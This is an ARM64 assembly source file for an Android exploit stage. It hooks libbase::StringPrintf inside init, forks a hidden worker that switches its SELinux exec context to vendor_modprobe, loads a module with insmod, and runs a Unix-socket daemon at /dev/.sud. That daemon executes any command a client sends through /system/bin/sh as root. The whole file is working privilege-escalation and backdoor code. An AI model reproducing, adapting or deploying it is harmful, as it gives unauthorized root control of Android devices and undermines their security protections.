    .arch armv8-a
    .include "include.inc"

    .global libbase_hzh4_start
    .global libbase_hzh4_data
    .global libbase_hzh4_len
    .global libbase_hzh4_first_inst_copy
    .global libbase_hzh4_ko_target_off
    .data

/* Compact HZH4 stage for libbase::StringPrintf. The daemon-ready marker is
 * only a transport signal; Java must still execute id -u and receive exactly
 * 0. Diagnostic dfws and inserr state is retained; cosmetic markers are not. */
.Lhzh4_stage_data:
libbase_hzh4_data:
mutex_file:       .asciz "/dev/df"
exe_path:         .asciz "/vendor/bin/insmod"
selinux_ctx:      .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:        .asciz "/proc/self/attr/exec"
err_file:         .asciz "/data/local/tmp/inserr"
mk_m0:            .asciz "/dev/dfm0"
worker_pid_file:  .asciz "/dev/dfWPID"
sudsock_path:     .asciz "/dev/.sud"
sh_path:          .asciz "/system/bin/sh"
mk_ws:            .asciz "/dev/dfws"
dash_c:           .asciz "-c"
ko_target:
    .ascii "/vendor/lib64/libstagefright_flacdec.so\0"
    .skip 8, 0
ko_target_end:
    .balign 4
libbase_hzh4_ko_target_off:
    .int ko_target - libbase_hzh4_data
    .align 4

libbase_hzh4_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!

    mov x8, SYS_getuid
    svc 0
    cbnz w0, return
    mov x8, SYS_gettid
    svc 0
    cmp w0, 1
    bne return

    /* One worker per boot: never re-arm the init hook after completion. */
    mov x0, -100
    adr x1, mutex_file
    movl x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, return

    sub sp, sp, 16
    mov x8, SYS_gettid
    svc 0
    str w0, [sp, 8]
    mov w9, #200
hk_retry:
    mov x8, SYS_clone
    add x4, sp, 8
    mov x3, xzr
    mov x2, xzr
    mov x1, xzr
    movl x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc 0
    cmp w0, #0
    bge hk_ok
    sub w9, w9, #1
    cbnz w9, hk_retry
    mov x0, -100
    adr x1, mutex_file
    mov x2, xzr
    mov x8, #35
    svc 0
    b return
hk_ok:
    str w0, [sp, 8]
    add sp, sp, 16
    cbnz w0, return

    /* Worker: load the bootstrap first, then serve one root shell per client. */
    sub sp, sp, 192
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    str w0, [sp, 24]
    cbz w0, grandchild
    str x0, [sp, 16]
    add x1, sp, 20
    mov x2, xzr
    mov x3, xzr
    mov x8, #SYS_wait4
    svc 0
    ldr w1, [sp, 20]
    cbnz w1, worker_cleanup

    mov x0, xzr
    mov x8, #166
    svc 0
    mov x0, #1
    movl x1, (1|0x80000)
    mov x2, xzr
    mov x8, #SYS_socket
    svc 0
    cmp w0, #0
    blt worker_cleanup
    mov x19, x0
    mov w9, #1
    strh w9, [sp, 64]
    adr x9, sudsock_path
    add x10, sp, #66
    mov x11, xzr
sv_path:
    ldrb w12, [x9, x11]
    strb w12, [x10, x11]
    add x11, x11, #1
    cbnz w12, sv_path
    mov x0, x19
    add x1, sp, #64
    mov x2, #110
    mov x8, #SYS_bind
    svc 0
    cmp w0, #0
    blt worker_cleanup
    mov x0, x19
    mov x1, #4
    mov x8, #SYS_listen
    svc 0
    cmp w0, #0
    blt worker_cleanup

    /* Publish the accept-loop worker before daemon-ready. Java transfers
     * root commands to the independent FIFO daemon, stops this PID and only
     * then allows native restoration to overwrite this stage. */
    mov x8, #SYS_getpid
    svc 0
    str w0, [sp, 28]
    mov x0, -100
    adr x1, worker_pid_file
    movl x2, (O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC)
    mov x3, #0444
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, worker_cleanup
    mov x10, x0
    mov x0, x10
    add x1, sp, #28
    mov x2, #4
    mov x8, #SYS_write
    svc 0
    mov x11, x0
    mov x0, x10
    mov x8, #SYS_close
    svc 0
    cmp x11, #4
    bne worker_cleanup

    mov x0, -100
    adr x1, mk_m0
    movl x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov x3, #0420
    mov x8, #SYS_openat
    svc 0
sv_accept:
    mov x0, x19
    mov x1, xzr
    mov x2, xzr
    mov x8, #SYS_accept
    svc 0
    cmp w0, #0
    blt sv_accept
    str x0, [sp, 24]
    ldr x0, [sp, 24]
    add x1, sp, #80
    mov x2, #96
    mov x8, #SYS_read
    svc 0
    cmp w0, #1
    blt sv_close
    add x9, sp, #80
    strb wzr, [x9, w0, sxtw]

    /* vfork is limited to the child that immediately execs /system/bin/sh. */
    mov x0, #(SIGCHLD|0x100|0x4000)
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x8, #SYS_clone
    svc 0
    cbz w0, sv_child
    blt sv_clonefail
    ldr x0, [sp, 24]
    mov x8, #SYS_close
    svc 0
    movn x0, #0
    add x1, sp, 20
    mov x2, xzr
    mov x3, xzr
    mov x8, #SYS_wait4
    svc 0
    b sv_wstat
sv_clonefail:
    str w0, [sp, 20]
sv_wstat:
    mov x0, -100
    adr x1, mk_ws
    movl x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov x3, #0444
    mov x8, #SYS_openat
    svc 0
    add x1, sp, #20
    mov x2, #4
    mov x8, #SYS_write
    svc 0
    b sv_accept
sv_close:
    ldr x0, [sp, 24]
    mov x8, #SYS_close
    svc 0
    b sv_accept
sv_child:
    adr x0, sh_path
    str x0, [sp, 0]
    adr x0, dash_c
    str x0, [sp, 8]
    add x0, sp, #80
    str x0, [sp, 16]
    str xzr, [sp, 24]
    mov x1, sp
    adr x0, sh_path
    mov x2, xzr
    mov x8, #SYS_execve
    svc 0
    mov x0, #127
    mov x8, #94
    svc 0
worker_cleanup:
    b myexit

grandchild:
    mov x0, -100
    adr x1, attr_exec
    movl x2, (O_WRONLY|O_CLOEXEC)
    mov x8, #SYS_openat
    svc 0
    adr x1, selinux_ctx
    mov x2, selinux_ctx_end - selinux_ctx
    mov x8, #SYS_write
    svc 0
    adr x1, exe_path
    str x1, [sp]
    adr x1, ko_target
    str x1, [sp, 8]
    str xzr, [sp, 16]
    mov x0, -100
    adr x1, err_file
    movl x2, (O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC)
    mov x3, #0644
    mov x8, #SYS_openat
    svc 0
    mov x1, x0
    mov x0, #2
    mov x2, xzr
    mov x8, #SYS_dup3
    svc 0
    adr x0, exe_path
    mov x1, sp
    mov x2, xzr
    mov x8, #SYS_execve
    svc 0
    mov x0, #1
    mov x8, #SYS_exit
    svc 0
myexit:
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
    b libbase_hzh4_first_inst_copy

/* Keep the exact 1168-byte layout measured against the HZH4 libbase image.
 * The branch above skips this unreachable zero fill. prepare_hook replaces
 * the first word below with StringPrintf's original instruction and the last
 * word with jmpback, so these must remain the final eight bytes. */
    .org 1160, 0
.Lhzh4_first_inst_copy:
libbase_hzh4_first_inst_copy:
    stp x29, x30, [sp, #-32]!
    b end
    /* Structural upper-bound check: the two instructions above end at 1168.
     * Any growth makes LLVM reject a backward .org; no bytes change today. */
    .org 1168, 0
end:
.Lhzh4_stage_end:
libbase_hzh4_end:
libbase_hzh4_len:
    .word libbase_hzh4_end - libbase_hzh4_data

.if (ko_target_end - ko_target) != 48
.error "HZH4 ko_target must remain a 48-byte bounded buffer"
.endif
/* LLVM rejects both exported and local label differences in .if after the
 * stage-padding .org. The two .org directives above are the assembler guards;
 * nativeRunAll independently requires offsets 1160 and 1168 before patching. */
